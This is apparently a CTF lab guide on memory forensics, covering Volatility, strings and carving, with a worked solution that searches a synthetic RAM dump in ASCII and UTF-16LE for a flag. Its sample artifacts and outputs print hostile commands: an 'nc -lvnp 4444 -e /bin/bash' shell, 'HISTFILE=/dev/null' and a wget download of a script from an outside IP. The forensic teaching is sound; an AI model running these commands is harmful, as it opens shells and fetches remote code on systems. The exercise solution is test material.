# Memory forensics

> **Category:** Digital Forensics · Memory · **Difficulty:** Beginner → Advanced · **Owner:** P1 · **Lab demo:** `solves/s11_memory_strings.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [File signatures and repairing headers](../file-signatures/README.md) · [Log analysis (authentication logs)](../log-analysis/README.md) · [Windows registry artifacts](../windows-registry/README.md)
> **Practice first:** exercise F11 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** A RAM capture holds what was live at that moment: processes, command lines, network connections, clipboard, decrypted data and keys. Volatility parses full OS dumps; strings and carving work on any dump.
- **Objective:** Find the evidence in memory, structure-aware (Volatility) or by searching raw bytes.
- **Concepts:** ASCII vs UTF-16LE strings, offsets and context, Volatility plugins and symbol tables.
- **Typical difficulty:** Beginner (strings/grep) → Advanced (Volatility on unusual kernels).

## Recognition

- Files named `*.raw`, `*.mem`, `*.vmem`, `*.lime`, `*.dmp`, sizes in hundreds of MB to GB.
- Questions about running processes, typed commands, clipboard, or passwords 'in memory'.

## Prerequisites

- `strings` default = 1-byte characters; `strings -el` = UTF-16LE (Windows text in RAM).
- Volatility 3 needs symbol tables for the exact kernel (Windows symbols download automatically; Linux needs an ISF built with dwarf2json).

## Tools

| Tool | When / why | Key command |
|---|---|---|
| Volatility 3 | Process lists, command lines, network, registry in memory (not run here: the lab image is synthetic) | `vol -f mem.raw windows.pslist` · `windows.cmdline` · `windows.netscan` · `linux.bash` |
| strings -t x [-el] | ASCII / UTF-16LE text with hex offsets | `strings -a -t x -el mem.raw \| grep -i pass` |
| xxd | Context around an offset | `xxd -s 0x5d2000 -l 64 mem.raw` |
| binwalk / foremost | Find and carve embedded files | `binwalk -e file` · `foremost -i file -o out` |

### Scripts and automation

- `challenges/shared/scripts/flag_search.py <file or folder> -r` (flag in plain/encoded form anywhere)
- `challenges/digital-forensics/scripts/carve.py file -x out/` (signature scan + extraction, like binwalk -e)

## Solving workflow

1. Hash the dump; identify the OS (`vol windows.info` / `banners.Banners`).
2. Volatility: pslist/pstree, cmdline, netscan, filescan + dumpfiles, consoles/bash, clipboard plugins.
3. Raw search in both encodings for keywords (flag format, 'pass', URLs, IPs).
4. Carve files (images, documents, zips) from the dump.

**If that fails:**
- Volatility can't find symbols → use strings/carving, or `banners` to find the kernel version and build symbols.
- Process memory dumps (`procdump`, `gcore`): same string/carve approach on a smaller file.

## Worked example (verified in the local lab)

`memdump.raw`: an 8 MB synthetic RAM excerpt (not a real OS image, so Volatility does not apply) with process command lines, shell history, a decoy and a clipboard buffer.

Challenge files (`public/11/`): `README.txt`, `memdump.raw`

<!-- BEGIN demo-code s11 -->
_File: `challenges/digital-forensics/scripts/lab/solves/s11_memory_strings.py`_

```python
"""11 Memory image: `strings` only finds 1-byte (ASCII) text; Windows and many apps keep UTF-16LE ("wide")
strings in RAM. Search both encodings, with offsets, and look at the context around hits."""
import re
from common import pub, sh, step, show, done, find_flag

m = pub("11", "memdump.raw")
data = m.read_bytes()
show("image", f"{len(data) // 1024 // 1024} MB")
step("ASCII strings: process command lines, environment, shell history, but no flag")
for pat in [rb"nc -lvnp[^\0]*", rb"HISTFILE=[^\0]*", rb"wget [^\n]*", rb"CTF\{[^}]*\}"]:
    for mm in re.finditer(pat, data):
        print(f"    {mm.start():#09x}  {mm.group().decode()}")
show("ASCII 'FLAG{' hits", len(re.findall(rb"FLAG\{", data)))
step("UTF-16LE strings (what `strings -el` shows)")
wide = re.finditer(rb"(?:[\x20-\x7e]\x00){6,}", data)
hits = [(w.start(), w.group().decode("utf-16-le")) for w in wide]
for off, s in hits:
    print(f"    {off:#09x}  {s}")
flag = next(find_flag(s) for _, s in hits if find_flag(s))
done(flag)
```
<!-- END demo-code s11 -->

Output of the verified run:

<!-- BEGIN demo-output s11 -->
```text
$ python3 solves/s11_memory_strings.py
image: 8 MB
[*] ASCII strings: process command lines, environment, shell history, but no flag
    0x0010046  nc -lvnp 4444 -e /bin/bash
    0x02a302f  HISTFILE=/dev/null
    0x03b1200  wget http://203.0.113.50/x.sh -O /tmp/.x
    0x06e0000  CTF{this_is_a_decoy_not_the_flag}
    ASCII 'FLAG{' hits: 0
[*] UTF-16LE strings (what `strings -el` shows)
    0x04c4000  C:\Users\victim\Desktop\passwords.xlsx
    0x05d2000  Clipboard: FLAG{wide_strings_hide_from_strings}
[+] FLAG: FLAG{wide_strings_hide_from_strings}
```
<!-- END demo-output s11 -->

**Why it works:** the clipboard text is stored as UTF-16LE, so plain `strings` (and grep on ASCII) never show it; `strings -el` does.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s11 -->
_File: `challenges/digital-forensics/scripts/lab/solves/s11_memory_strings.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 11 Memory image from a Kali terminal: strings -a (ASCII) and strings -el (16-bit little-endian, i.e. UTF-16LE),
# with -t x offsets so you can jump to the context with xxd. (Real OS dumps: Volatility 3, see the guide.)
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=11; M=../public/$N/memdump.raw
strings -a -t x $M | grep -E 'nc -lvnp|HISTFILE|wget|CTF\{' 
echo "[*] ASCII FLAG hits: $(strings -a $M | grep -c 'FLAG{' || true)"
strings -a -t x -el $M | tee /tmp/f$N
off=$(grep FLAG /tmp/f$N | awk '{print $1}'); xxd -s 0x$off -l 48 $M
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/f$N | head -1)"
```
<!-- END demo-kali s11 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s11 -->
```text
$ bash solves/s11_memory_strings.sh
10046 nc -lvnp 4444 -e /bin/bash
 2a302f HISTFILE=/dev/null
 3b1200 wget http://203.0.113.50/x.sh -O /tmp/.x
 6e0000 CTF{this_is_a_decoy_not_the_flag}
[*] ASCII FLAG hits: 0
 4c4000 C:\Users\victim\Desktop\passwords.xlsx
 5d2000 Clipboard: FLAG{wide_strings_hide_from_strings}
005d2000: 4300 6c00 6900 7000 6200 6f00 6100 7200  C.l.i.p.b.o.a.r.
005d2010: 6400 3a00 2000 4600 4c00 4100 4700 7b00  d.:. .F.L.A.G.{.
005d2020: 7700 6900 6400 6500 5f00 7300 7400 7200  w.i.d.e._.s.t.r.
[+] FLAG: FLAG{wide_strings_hide_from_strings}
```
<!-- END demo-kali-output s11 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Searching ASCII only.
- Trusting the first FLAG-looking string (decoys are common).

### Advanced techniques and variations

- `windows.hashdump`, `lsadump` for credentials; `windows.malfind` for injected code.
- Linux: build an ISF with dwarf2json for the challenge kernel.

## Quick reference

| Clue / situation | First action |
|---|---|
| Windows RAM image | `vol windows.pslist`, `cmdline`, `netscan` |
| Nothing in `strings` | `strings -el` (UTF-16LE) |
